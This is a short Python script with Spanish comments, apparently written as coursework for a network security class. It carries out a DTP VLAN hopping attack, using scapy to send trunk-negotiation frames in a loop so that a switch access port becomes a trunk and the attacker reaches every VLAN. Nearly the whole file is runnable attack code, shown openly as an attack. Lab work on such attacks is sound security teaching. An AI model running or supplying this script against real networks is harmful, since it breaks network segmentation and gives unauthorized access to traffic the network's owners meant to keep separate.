#!/usr/bin/env python3
# =============================================================
#  Ataque   : DTP VLAN Hopping (negociacion forzada de troncal)
#  Autor    : Jonathan Sencion
#  Matricula : 20250851
#  Materia  : Seguridad de Redes - ITLA
#  Objetivo : Convertir un puerto de acceso en modo dinamico
#             (dynamic auto/desirable) en un enlace TRONCAL
#             enviando tramas DTP, para obtener acceso a todas
#             las VLANs de la red (VLAN hopping).
# =============================================================
import sys
import time
from scapy.contrib.dtp import negotiate_trunk

# Interfaz conectada al puerto del switch (por defecto eth0)
IFACE = sys.argv[1] if len(sys.argv) > 1 else "eth0"


def main():
    print("[*] DTP VLAN Hopping - Jonathan Sencion (20250851)")
    print(f"[*] Enviando tramas DTP por {IFACE} para forzar un troncal...")
    print("[*] Deja el ataque corriendo. (Ctrl+C para detener)")
    try:
        while True:
            # negotiate_trunk anuncia que el atacante desea formar troncal.
            # Se envia en bucle para que el switch vea un vecino persistente.
            negotiate_trunk(iface=IFACE)
            time.sleep(5)
    except KeyboardInterrupt:
        print("\n[!] Ataque detenido por el usuario.")


if __name__ == "__main__":
    main()
